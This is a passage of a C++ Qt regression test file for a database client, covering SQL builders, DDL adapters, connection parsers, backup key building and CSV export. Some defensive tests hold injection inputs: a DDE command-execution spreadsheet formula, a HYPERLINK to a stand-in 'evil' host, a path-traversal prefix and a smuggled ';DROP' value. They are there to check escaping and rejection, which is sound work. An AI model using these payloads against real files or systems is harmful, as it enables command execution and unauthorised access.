        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::Rqlite;
        p.host = QStringLiteral("rqlite.corp");
        p.port = 4443;
        p.tls = true;
        QCOMPARE(quesail::buildRqliteEndpointUrl(p, QByteArrayLiteral("/db/query")),
                 QStringLiteral("https://rqlite.corp:4443/db/query"));

        quesail::ConnectionProfile bare;
        bare.driver = quesail::DatabaseKind::Rqlite;
        bare.host = QStringLiteral("127.0.0.1");
        bare.port = 0;
        bare.tls = false;
        QCOMPARE(quesail::buildRqliteEndpointUrl(bare, QByteArrayLiteral("db/execute")),
                 QStringLiteral("http://127.0.0.1:4001/db/execute"));
    }

    // AA4 (primary-mirror#16840): SQLite LocalStore WAL checkpoint & size health check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("workspace.sqlite"));
        quesail::LocalStore store(dbPath);
        store.putDocument(QStringLiteral("k1"), QByteArrayLiteral("{\"ok\":true}"));
        qint64 walAfter = -1;
        QVERIFY(store.checkpointWal(&walAfter));
        QCOMPARE(walAfter, qint64(0));
        const auto health = quesail::checkSqliteWalHealth(dbPath, 1024);
        QVERIFY(health.dbBytes > 0);
        QVERIFY(!health.exceedsThreshold);
    }

    // AA5 (primary-mirror#16645): Cross-version Schema Compare DDL compatibility adapter
    {
        const QString mysql8Ddl = QStringLiteral(
            "CREATE TABLE t (id BIGINT, secret INT INVISIBLE, CONSTRAINT chk CHECK (id > 0) NOT ENFORCED) COLLATE=utf8mb4_0900_ai_ci;");
        QStringList notes;
        const QString downgraded = quesail::adaptDdlForTargetVersion(
            mysql8Ddl, quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL5_7, &notes);
        QVERIFY(downgraded.contains(QStringLiteral("utf8mb4_general_ci")));
        QVERIFY(!downgraded.contains(QStringLiteral("INVISIBLE")));
        QVERIFY(!downgraded.contains(QStringLiteral("NOT ENFORCED")));
        QCOMPARE(notes.size(), 3);
    }

    // AA6 (primary-mirror#16795): Streaming qint64 SQL file statement/line scanner
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("dump.sql"));
        {
            QFile f(path);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-- comment ; ignored\nINSERT INTO t VALUES ('a;b');\n/* block ; comment */\nSELECT 1;\n");
        }
        const auto stats = quesail::scanSqlFileStats(path);
        QVERIFY2(stats.error.isEmpty(), qPrintable(stats.error));
        QCOMPARE(stats.lineCount, qint64(4));
        QCOMPARE(stats.statementCount, qint64(2));
        QVERIFY(stats.totalBytes > 40);
    }

    // AA7 (dbeaver#18393): DuckDB Parquet export SQL builder
    {
        const QString copySql = quesail::buildDuckDbCopyToParquetSql(
            QStringLiteral("SELECT * FROM events;"),
            QStringLiteral("/tmp/out's.parquet"),
            quesail::ParquetCompression::Zstd);
        QCOMPARE(copySql, QStringLiteral("COPY (SELECT * FROM events) TO '/tmp/out''s.parquet' (FORMAT PARQUET, COMPRESSION ZSTD)"));
    }

    // AA8 (TablePlus#2921): GCP ADC non-secret credentials discovery
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString adcPath = dir.filePath(QStringLiteral("application_default_credentials.json"));
        {
            QFile f(adcPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArrayLiteral(
                "{\"type\":\"authorized_user\",\"quota_project_id\":\"analytics-prod\","
                "\"client_secret\":\"must-not-expose\",\"refresh_token\":\"1//secret\"}"));
        }
        const auto adc = quesail::discoverGcpAdcCredentials(adcPath);
        QVERIFY2(adc.found, qPrintable(adc.error));
        QCOMPARE(adc.credentialType, QStringLiteral("authorized_user"));
        QCOMPARE(adc.projectId, QStringLiteral("analytics-prod"));
    }

    // AA9 (TablePlus#607): Table column reordering & MySQL MODIFY COLUMN AFTER / FIRST
    {
        quesail::ConnectionProfile mysqlProfile;
        mysqlProfile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id"); c1.type = QStringLiteral("BIGINT"); c1.nullable = false;
        c2.name = QStringLiteral("email"); c2.type = QStringLiteral("VARCHAR(128)"); c2.nullable = true;
        c3.name = QStringLiteral("name"); c3.type = QStringLiteral("VARCHAR(64)"); c3.nullable = false;
        tbl.columns << c1 << c2 << c3;

        const auto moveFirst = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 0);
        QVERIFY(moveFirst.supportedInPlace);
        QVERIFY(moveFirst.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL FIRST")));

        const auto moveAfter = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 1);
        QVERIFY(moveAfter.supportedInPlace);
        QVERIFY(moveAfter.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL AFTER `id`")));

        QVERIFY(quesail::reorderTableColumns(tbl, 2, 1));
        QCOMPARE(tbl.columns.at(1).name, QStringLiteral("name"));
    }

    // AA10 (primary-mirror#17006): OpenGauss/PostgreSQL sequence create & setval sync DDL
    {
        quesail::SequenceSyncSpec spec;
        spec.schema = QStringLiteral("public");
        spec.name = QStringLiteral("orders_id_seq");
        spec.incrementBy = 1;
        spec.startValue = 1;
        spec.cacheSize = 20;
        spec.lastValue = 4200;
        spec.isCalled = true;

        const QStringList stmts = quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, spec);
        QCOMPARE(stmts.size(), 2);
        QVERIFY(stmts.at(0).contains(QStringLiteral("CREATE SEQUENCE IF NOT EXISTS \"public\".\"orders_id_seq\"")));
        QVERIFY(stmts.at(1).contains(QStringLiteral("SELECT setval('\"public\".\"orders_id_seq\"', 4200, true);")));
    }
}

void WorkbenchRegressionTest::testSprintAABugFixesAndRegressions() {
    // AA1 regression (primary-mirror#17001): Clearing Oracle comment uses IS '', never IS NULL (ORA-01780)
    {
        quesail::ConnectionProfile ora;
        ora.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.object = QStringLiteral("EMP");
        const QString clearCol = quesail::oracleCommentDdl(ora, node, QStringLiteral("NOTE"), QString());
        QVERIFY(clearCol.endsWith(QStringLiteral("IS ''")));
        QVERIFY(!clearCol.contains(QStringLiteral("IS NULL")));
    }

    // AA5 regression (primary-mirror#16645): PG12 strips CREATE OR REPLACE TRIGGER & MySQL 8 stays unchanged
    {
        const QString pgTrig = QStringLiteral("CREATE OR REPLACE TRIGGER trg_u AFTER UPDATE ON t FOR EACH ROW EXECUTE FUNCTION f();");
        const QString adapted = quesail::adaptDdlForTargetVersion(
            pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL12);
        QVERIFY(adapted.startsWith(QStringLiteral("CREATE TRIGGER trg_u")));
        QCOMPARE(quesail::adaptDdlForTargetVersion(pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL16),
                 pgTrig);
    }

    // AA6 & AA9 & AA10 regressions: Cancelled SQL scan, non-MySQL rebuild notice, invalid seq spec
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString p = dir.filePath(QStringLiteral("cancel.sql"));
        {
            QFile f(p);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;");
        }
        auto cancel = quesail::cancellation();
        cancel->store(true);
        const auto cancelled = quesail::scanSqlFileStats(p, cancel);
        QVERIFY(cancelled.cancelled);

        quesail::ConnectionProfile pgProfile;
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        tbl.columns << quesail::TableColumn{{}, QStringLiteral("a"), QStringLiteral("int")}
                    << quesail::TableColumn{{}, QStringLiteral("b"), QStringLiteral("int")};
        const auto plan = quesail::buildColumnReorderSql(pgProfile, tbl, 1, 0);
        QVERIFY(!plan.supportedInPlace);
        QVERIFY(plan.requiresTableRebuild);

        quesail::SequenceSyncSpec invalidSeq;
        invalidSeq.name = QStringLiteral("bad_seq");
        invalidSeq.incrementBy = 0;
        QVERIFY(quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, invalidSeq).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintABFeatures() {
    // AB1 (primary-mirror#16982 + #16702): Oracle DDL display toggles & Oracle 11g view source fallback SQL
    {
        const QString rawDdl = QStringLiteral(
            "CREATE TABLE \"APP\".\"ORDERS\" (\n"
            "  \"ID\" NUMBER NOT NULL\n"
            ") SEGMENT CREATION IMMEDIATE PCTFREE 10 LOGGING STORAGE(INITIAL 65536 NEXT 1048576) TABLESPACE \"USERS\";");
        quesail::OracleDdlDisplayOptions opts;
        opts.includeStorage = false;
        opts.includeTablespace = false;
        opts.includeSegmentAttributes = false;
        opts.includeSchemaPrefix = false;
        const QString compact = quesail::formatOracleDdlForDisplay(rawDdl, opts);
        QVERIFY(compact.contains(QStringLiteral("CREATE TABLE \"ORDERS\"")));
        QVERIFY(!compact.contains(QStringLiteral("STORAGE(")));
        QVERIFY(!compact.contains(QStringLiteral("TABLESPACE")));
        QVERIFY(!compact.contains(QStringLiteral("PCTFREE")));

        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("hr"), QStringLiteral("emp_v")),
                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'HR' AND VIEW_NAME = 'EMP_V'"));
    }

    // AB2 (primary-mirror#16695 + #16847): OceanBase Oracle source SQL & safe CLOB projection
    {
        QCOMPARE(quesail::oceanBaseOracleSourceSql(QStringLiteral("sys"), QStringLiteral("proc_a"), QStringLiteral("PACKAGE BODY")),
                 QStringLiteral("SELECT TEXT FROM ALL_SOURCE WHERE OWNER = 'SYS' AND NAME = 'PROC_A' AND TYPE = 'PACKAGE BODY' ORDER BY LINE"));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBaseOracle, 4000),
                 QStringLiteral("DBMS_LOB.SUBSTR(\"payload\", 4000, 1) AS \"payload\""));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBase, 2000),
                 QStringLiteral("LEFT(`payload`, 2000) AS `payload`"));
    }

    // AB3 (primary-mirror#16823): OpenGauss PG-dump sanitizer
    {
        const QString pgDump = QStringLiteral(
            "SET default_table_access_method = heap;\n"
            "SET idle_in_transaction_session_timeout = 0;\n"
            "CREATE TABLE items (id BIGINT GENERATED ALWAYS AS IDENTITY PRIMARY KEY, name TEXT);");
        QStringList notes;
        const QString adapted = quesail::sanitizePgDumpForOpenGauss(pgDump, &notes);
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET default_table_access_method")));
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET idle_in_transaction_session_timeout")));
        QVERIFY(adapted.contains(QStringLiteral("BIGSERIAL PRIMARY KEY")));
        QCOMPARE(notes.size(), 2);
    }

    // AB4 (primary-mirror#16689): MongoDB collection validation & listCollections command
    {
        QVERIFY(quesail::isValidMongoCollectionName(QStringLiteral("orders_2026")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("system.users")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("bad$name")));
        const QJsonObject cmd = quesail::mongoListCollectionsCommand(true, true);
        QCOMPARE(cmd.value(QStringLiteral("listCollections")).toInt(), 1);
        QVERIFY(cmd.value(QStringLiteral("nameOnly")).toBool());
        QVERIFY(cmd.value(QStringLiteral("filter")).isObject());
    }

    // AB5 (HeidiSQL#156): Composite multi-column FK jump WHERE builder
    {
        const QString whereSql = quesail::buildCompositeFkJumpFilterSql(
            {QStringLiteral("tenant_id"), QStringLiteral("user_id")},
            {QVariant(7), QVariant(QStringLiteral("u_99"))},
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(whereSql, QStringLiteral("\"tenant_id\" = 7 AND \"user_id\" = 'u_99'"));
    }

    // AB6 (primary-mirror#16673): File Associations settings persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.fileAssociations.associateSql = true;
        saved.fileAssociations.associateParquet = true;
        saved.fileAssociations.associateCsv = true;
        saved.fileAssociations.associateDuckDb = false;
        saveApplicationSettings(path, saved);

        const ApplicationSettings loaded = loadApplicationSettings(path);
        QVERIFY(loaded.fileAssociations.associateSql);
        QVERIFY(loaded.fileAssociations.associateParquet);
        QVERIFY(loaded.fileAssociations.associateCsv);
        QVERIFY(!loaded.fileAssociations.associateDuckDb);
    }

    // AB7 (primary-mirror#16678): Remote backup object key & retention pruner
    {
        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString key = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("prod-backups"), QStringLiteral("Main PG"), QStringLiteral("orders_db"),
            QStringLiteral("sql.gz"), dt);
        QCOMPARE(key, QStringLiteral("prod-backups/Main_PG/orders_db_20261214T073000Z.sql.gz"));

        const qint64 dayMs = 86400000LL;
        const qint64 now = 100 * dayMs;
        const QVector<QPair<QString, qint64>> existing{
            {QStringLiteral("k_newest"), now - 1 * dayMs},
            {QStringLiteral("k_mid"), now - 5 * dayMs},
            {QStringLiteral("k_overcount"), now - 10 * dayMs},
            {QStringLiteral("k_expired"), now - 45 * dayMs}
        };
        const QStringList expired = quesail::selectExpiredBackupKeys(existing, {2, 30}, now);
        QCOMPARE(expired, (QStringList{QStringLiteral("k_expired"), QStringLiteral("k_overcount")}));
    }

    // AB8 (primary-mirror#16786): MariaDB/MySQL dump diagnostics & flag sanitizer
    {
        const QString diag = quesail::diagnoseDatabaseDumpError(
            quesail::DatabaseKind::MariaDB,
            QStringLiteral("mysqldump: Couldn't execute 'SHOW CREATE TABLE': KEY_PROVIDER_UNAVAILABLE"));
        QVERIFY(diag.contains(QStringLiteral("KEY_PROVIDER_UNAVAILABLE")));

        const QStringList rawArgs{QStringLiteral("--single-transaction"), QStringLiteral("--column-statistics=0"),
                                  QStringLiteral("--set-gtid-purged=OFF"), QStringLiteral("--databases")};
        const QStringList mariaArgs = quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MariaDB, rawArgs);
        QCOMPARE(mariaArgs, (QStringList{QStringLiteral("--single-transaction"), QStringLiteral("--databases")}));
        QCOMPARE(quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MySQL, rawArgs), rawArgs);
    }

    // AB9 (primary-mirror#16763): Multi-result-set summary
    {
        quesail::QueryResult f1, f2, f3;
        f1.columns = {QStringLiteral("id")}; f1.rows = {{1}, {2}};
        f2.affectedRows = 5;
        f3.columns = {QStringLiteral("name")}; f3.rows = {{QStringLiteral("alice")}};
        const auto sum = quesail::summarizeMultiResultBatch({f1, f2, f3});
        QCOMPARE(sum.totalFrames, 3);
        QCOMPARE(sum.tabularFrames, 2);
        QCOMPARE(sum.totalReturnedRows, qint64(3));
        QCOMPARE(sum.totalAffectedRows, qint64(5));
        QCOMPARE(sum.tabularIndices, (QVector<int>{0, 2}));
    }

    // AB10 (primary-mirror#16741): Tree scroll anchor capture & restore
    {
        QTreeWidget tree;
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
            if (i == 25)
                tree.setCurrentItem(item);
        }
        tree.resize(200, 120);
        tree.show();
        const auto anchor = quesail::ui::captureTreeScrollAnchor(tree);
        QCOMPARE(anchor.currentItemKey, QStringLiteral("id_25"));

        tree.clear();
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
        }
        quesail::ui::restoreTreeScrollAnchor(tree, anchor);
        QVERIFY(tree.currentItem() != nullptr);
        QCOMPARE(tree.currentItem()->data(0, Qt::UserRole).toString(), QStringLiteral("id_25"));
    }
}

void WorkbenchRegressionTest::testSprintABBugFixesAndRegressions() {
    // AB1/AB2 SQL quote escaping regressions
    {
        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("o'brien"), QStringLiteral("v'1")),
                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'O''BRIEN' AND VIEW_NAME = 'V''1'"));
        QVERIFY(quesail::oceanBaseOracleSourceSql(QStringLiteral("app"), QStringLiteral("p1"), QStringLiteral("INVALID;DROP"))
                    .contains(QStringLiteral("TYPE = 'PROCEDURE'")));
    }

    // AB4 / AB5 / AB7 security & edge-case regressions
    {
        QVERIFY(!quesail::isValidMongoCollectionName(QString()));
        QVERIFY(!quesail::isValidMongoCollectionName(QString::fromLatin1("orders\0bad", 10)));
        QVERIFY(quesail::buildCompositeFkJumpFilterSql({QStringLiteral("a")}, {1, 2}, quesail::DatabaseKind::MySQL).isEmpty());

        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString safeKey = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("/../../etc/backups"), QStringLiteral("../prod"), QStringLiteral("app"), QStringLiteral("sql"), dt);
        QVERIFY(!safeKey.contains(QStringLiteral("..")));
        QVERIFY(!safeKey.startsWith(QLatin1Char('/')));
    }
}

void WorkbenchRegressionTest::testSprintACFeatures() {
    // AC1 (primary-mirror#16484): Spreadsheet formula injection protection in CSV export
    {
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("=SUM(A1:A2)")), QStringLiteral("'=SUM(A1:A2)"));
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("+cmd|' /C calc'!A0")), QStringLiteral("'+cmd|' /C calc'!A0"));
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("-42.5")), QStringLiteral("-42.5"));

        quesail::QueryResult res;
        res.columns = {QStringLiteral("formula"), QStringLiteral("balance")};
        res.rows = {{QStringLiteral("=HYPERLINK(\"http://evil\")"), QStringLiteral("-123.45")}};
        quesail::ExportOptions opts;
        opts.escapeSpreadsheetFormulas = true;
        const QString csv = QString::fromUtf8(quesail::exportResult(
            res, quesail::ResultExportFormat::Csv, quesail::DatabaseKind::MySQL, {}, opts));
        QVERIFY(csv.contains(QStringLiteral("'=HYPERLINK")));
        QVERIFY(csv.contains(QStringLiteral("-123.45")));
    }

    // AC2 (primary-mirror#16482): Relax NOT NULL on text columns when migrating SQL Server/MySQL to Oracle
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn pkCol, strCol, numCol;
        pkCol.name = QStringLiteral("id"); pkCol.type = QStringLiteral("VARCHAR(32)"); pkCol.nullable = false; pkCol.primaryKey = 1;
        strCol.name = QStringLiteral("remark"); strCol.type = QStringLiteral("NVARCHAR(200)"); strCol.nullable = false;
        numCol.name = QStringLiteral("amount"); numCol.type = QStringLiteral("DECIMAL(10,2)"); numCol.nullable = false;
        tbl.columns << pkCol << strCol << numCol;

        QStringList relaxed;
        const quesail::TableDefinition oraTbl = quesail::relaxTextNotNullForOracle(tbl, &relaxed);
        QVERIFY(!oraTbl.columns.at(0).nullable); // PK stays NOT NULL
        QVERIFY(oraTbl.columns.at(1).nullable);  // text relaxed
        QVERIFY(!oraTbl.columns.at(2).nullable); // numeric stays NOT NULL
        QCOMPARE(relaxed, (QStringList{QStringLiteral("remark")}));
    }

    // AC3 (primary-mirror#16456): obclient CLI command parser
    {
        QString err;
        const auto parsed = quesail::parseObClientCommand(
            QStringLiteral("obclient -h10.0.0.5 -P2883 -uroot@tenant1#obcluster -pMySecret -Dshop_db --ssl-mode=REQUIRED"),
            &err);
        QVERIFY2(parsed.has_value(), qPrintable(err));
        QCOMPARE(parsed->driver, quesail::DatabaseKind::OceanBase);
        QCOMPARE(parsed->host, QStringLiteral("10.0.0.5"));
        QCOMPARE(parsed->port, 2883);
        QCOMPARE(parsed->user, QStringLiteral("root@tenant1#obcluster"));
        QCOMPARE(parsed->database, QStringLiteral("shop_db"));
        QVERIFY(parsed->tls);
        QVERIFY(parsed->password.isEmpty());
    }

    // AC4 (primary-mirror#16442): Inline pasted SSH private key validator & normalizer
    {
        QString norm;
        const QString rawKey = QStringLiteral(
            "\r\n-----BEGIN OPENSSH PRIVATE KEY-----\r\n"
            "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\r\n"
            "-----END OPENSSH PRIVATE KEY-----\r\n\r\n");
        const auto diag = quesail::validateInlineSshPrivateKeyText(rawKey, false, &norm);
        QCOMPARE(diag.code, quesail::SshKeyDiagnosticCode::Ok);
        QVERIFY(diag.usable);
        QVERIFY(!norm.contains(QLatin1Char('\r')));
        QVERIFY(norm.endsWith(QLatin1Char('\n')));
    }

    // AC5 (primary-mirror#16431): Kafka topic config parser & validator
    {
        QString err;
        const auto cfgs = quesail::parseAndValidateKafkaTopicConfigs(
            QStringLiteral("# comment\nretention.ms=604800000\ncleanup.policy=compact\ncompression.type=zstd\n"), &err);
        QVERIFY2(err.isEmpty(), qPrintable(err));
        QCOMPARE(cfgs.value(QStringLiteral("retention.ms")), QStringLiteral("604800000"));
        QCOMPARE(cfgs.value(QStringLiteral("cleanup.policy")), QStringLiteral("compact"));
    }

    // AC6 (primary-mirror#16532 + #16569): MongoDB URI parser & Navicat 17 .ncx MongoDB import
    {
        const auto cfg = quesail::parseMongoConnectionUri(
            QStringLiteral("mongodb+srv://alice:Secret123@n1.example.net,n2.example.net/orders?replicaSet=rs0&authSource=admin"));
        QVERIFY2(cfg.error.isEmpty(), qPrintable(cfg.error));
        QVERIFY(cfg.srv);
        QVERIFY(cfg.tls);
        QVERIFY(cfg.hadEmbeddedPassword);
        QCOMPARE(cfg.username, QStringLiteral("alice"));
        QCOMPARE(cfg.database, QStringLiteral("orders"));
        QCOMPARE(cfg.replicaSet, QStringLiteral("rs0"));
        QCOMPARE(cfg.authSource, QStringLiteral("admin"));
        QCOMPARE(cfg.hosts.size(), 2);

        const QByteArray ncx =
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            "<Connections>\n"
            "  <Connection ConnType=\"MongoDB\" ConnectionName=\"ProdMongo\" "
            "Uri=\"mongodb://dev:pw@mongo1.internal:27018,mongo2.internal:27018/app?replicaSet=rsMain&amp;authSource=admin\" />\n"
            "</Connections>\n";
        quesail::WorkspaceProfiles existing;
        const auto plan = quesail::parseThirdPartyConnections(ncx, QStringLiteral("navicat.ncx"), existing, quesail::ThirdPartyClientKind::Navicat);
        QCOMPARE(plan.items.size(), 1);
        const auto &prof = plan.items.first().profile;
        QCOMPARE(prof.driver, quesail::DatabaseKind::MongoDb);
        QCOMPARE(prof.host, QStringLiteral("mongo1.internal"));
        QCOMPARE(prof.port, 27018);
        QCOMPARE(prof.database, QStringLiteral("app"));
        QVERIFY(prof.advanced.extraOptions.contains(QStringLiteral("replicaSet=rsMain")));
        QVERIFY(prof.advanced.extraOptions.contains(QStringLiteral("authSource=admin")));
        QVERIFY(prof.password.isEmpty());
    }

    // AC7 (primary-mirror#16598): Redis Cluster multi-node aggregate SCAN cursor tracker
    {
        quesail::RedisClusterScanCursor cur = quesail::decodeRedisClusterScanCursor(QStringLiteral("0"));
        cur = quesail::advanceRedisClusterScanCursor(cur, QByteArrayLiteral("42"), 3);
        QCOMPARE(cur.nodeIndex, 0);
        QCOMPARE(cur.nodeCursor, QByteArrayLiteral("42"));
        QVERIFY(!cur.completed);
        QCOMPARE(quesail::encodeRedisClusterScanCursor(cur), QStringLiteral("0:42"));

        cur = quesail::advanceRedisClusterScanCursor(cur, QByteArrayLiteral("0"), 3);
        QCOMPARE(cur.nodeIndex, 1);
        QCOMPARE(cur.nodeCursor, QByteArrayLiteral("0"));
        QVERIFY(!cur.completed);

        cur = quesail::advanceRedisClusterScanCursor({2, QByteArrayLiteral("99"), false}, QByteArrayLiteral("0"), 3);
        QVERIFY(cur.completed);
        QCOMPARE(quesail::encodeRedisClusterScanCursor(cur), QStringLiteral("0"));
    }

    // AC8 (primary-mirror#16601): Db2 LUW user functions catalog SQL
    {
        const QString sql = quesail::db2UserFunctionsCatalogSql(QStringLiteral("APP_SCHEMA"));
        QVERIFY(sql.contains(QStringLiteral("SYSCAT.ROUTINES")));
        QVERIFY(sql.contains(QStringLiteral("ROUTINETYPE = 'F'")));
        QVERIFY(sql.contains(QStringLiteral("ROUTINESCHEMA = 'APP_SCHEMA'")));
    }

    // AC9 (primary-mirror#16421): Neo4j relationship preview Cypher helper
    {
        QVERIFY(quesail::cypherReturnsOnlyNodesHint(QStringLiteral("MATCH (n:User) RETURN n LIMIT 25")));
        QVERIFY(!quesail::cypherReturnsOnlyNodesHint(QStringLiteral("MATCH (n)-[r]->(m) RETURN n, r, m")));
        const QString graphCypher = quesail::buildNeo4jGraphPreviewCypher(QStringLiteral("Person"), 50);
        QVERIFY(graphCypher.contains(QStringLiteral("OPTIONAL MATCH (n)-[r]-(m) RETURN n, r, m LIMIT 50")));
    }

    // AC10 (primary-mirror#16602): Unknown database recovery error matcher
    {
        QString dbName;
        QVERIFY(quesail::isUnknownDatabaseError(QStringLiteral("ERROR 1049 (42000): Unknown database 'legacy_db'"), &dbName));
        QCOMPARE(dbName, QStringLiteral("legacy_db"));
        QVERIFY(quesail::isUnknownDatabaseError(QStringLiteral("FATAL: database \"shop_v2\" does not exist"), &dbName));
        QCOMPARE(dbName, QStringLiteral("shop_v2"));
    }
}

void WorkbenchRegressionTest::testSprintACBugFixesAndRegressions() {
    // AC3 & AC4 & AC5 regressions: invalid CLI/keys/Kafka config rejected cleanly
    {
        QString err;
        QVERIFY(!quesail::parseObClientCommand(QStringLiteral("obclient -P2881 -uroot"), &err).has_value());
        QVERIFY(!err.isEmpty());

        const auto obOra = quesail::parseObClientCommand(QStringLiteral("obclient -h127.0.0.1 -uUSER@oracle"), &err);
        QVERIFY(obOra.has_value());
        QCOMPARE(obOra->driver, quesail::DatabaseKind::OceanBaseOracle);

        QCOMPARE(quesail::validateInlineSshPrivateKeyText(QStringLiteral("PuTTY-User-Key-File-2: ssh-rsa")).code,
                 quesail::SshKeyDiagnosticCode::PuttyPpkUnsupported);
        QCOMPARE(quesail::validateInlineSshPrivateKeyText(
                     QStringLiteral("-----BEGIN ENCRYPTED PRIVATE KEY-----\nABC\n-----END ENCRYPTED PRIVATE KEY-----"), false).code,
                 quesail::SshKeyDiagnosticCode::PassphraseRequired);

        QString kErr;
        QVERIFY(quesail::parseAndValidateKafkaTopicConfigs(QStringLiteral("segment.bytes=128"), &kErr).isEmpty());
        QVERIFY(!kErr.isEmpty());
        QVERIFY(quesail::parseAndValidateKafkaTopicConfigs(QStringLiteral("compression.type=brotli"), &kErr).isEmpty());
        QVERIFY(!kErr.isEmpty());
    }

    // AC7 & AC10 regressions
    {
        QVERIFY(quesail::advanceRedisClusterScanCursor({0, QByteArrayLiteral("0"), false}, QByteArrayLiteral("0"), 0).completed);
        QString missing;
        QVERIFY(!quesail::isUnknownDatabaseError(QStringLiteral("Access denied for user 'root'"), &missing));
        QVERIFY(missing.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintADFeatures() {
    // AD1 (primary-mirror#16539): Oracle DBMS_OUTPUT enable & fetch PL/SQL builders
    {
        QCOMPARE(quesail::oracleDbmsOutputEnableSql(500000),
                 QStringLiteral("BEGIN DBMS_OUTPUT.ENABLE(500000); END;"));
        const QString fetchSql = quesail::oracleDbmsOutputFetchSql(100);
        QVERIFY(fetchSql.contains(QStringLiteral("DBMS_OUTPUT.GET_LINE")));
        QVERIFY(fetchSql.contains(QStringLiteral("WHILE l_count < 100 LOOP")));
    }

    // AD2 (primary-mirror#16499): Password expiry detection & redacted change password SQL preview
    {
        QVERIFY(quesail::isAccountPasswordExpiredError(quesail::DatabaseKind::Oracle,
                                                       QStringLiteral("ORA-28001: the password has expired")));
        QVERIFY(quesail::isAccountPasswordExpiredError(quesail::DatabaseKind::MySQL,
                                                       QStringLiteral("ERROR 1820 (HY000): You must reset your password")));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::MySQL, QStringLiteral("alice"), QStringLiteral("localhost")),
                 QStringLiteral("ALTER USER 'alice'@'localhost' IDENTIFIED BY '<new_password>';"));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("alice")),
                 QStringLiteral("ALTER USER \"alice\" WITH PASSWORD '<new_password>';"));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::SQLServer, QStringLiteral("alice")),
                 QStringLiteral("ALTER LOGIN [alice] WITH PASSWORD = N'<new_password>';"));
    }

    // AD3 (primary-mirror#15894 + #16428): MongoDB form auth query builder
    {
        quesail::MongoFormAuthOptions opts;
        opts.authSource = QStringLiteral("app_auth");
        opts.authMechanism = QStringLiteral("scram-sha-256");
        opts.replicaSet = QStringLiteral("rs0");
        opts.tls = true;
        const QString qs = quesail::buildMongoAuthQueryString(opts);
        QVERIFY(qs.contains(QStringLiteral("authSource=app_auth")));
        QVERIFY(qs.contains(QStringLiteral("authMechanism=SCRAM-SHA-256")));
        QVERIFY(qs.contains(QStringLiteral("replicaSet=rs0")));
        QVERIFY(qs.contains(QStringLiteral("tls=true")));
    }

    // AD4 (primary-mirror#16084): Kafka message preview time-range filter
    {
        quesail::KafkaTimeWindow win{1000LL, 5000LL};
        QString err;
        QVERIFY(quesail::validateKafkaTimeWindow(win, &err));
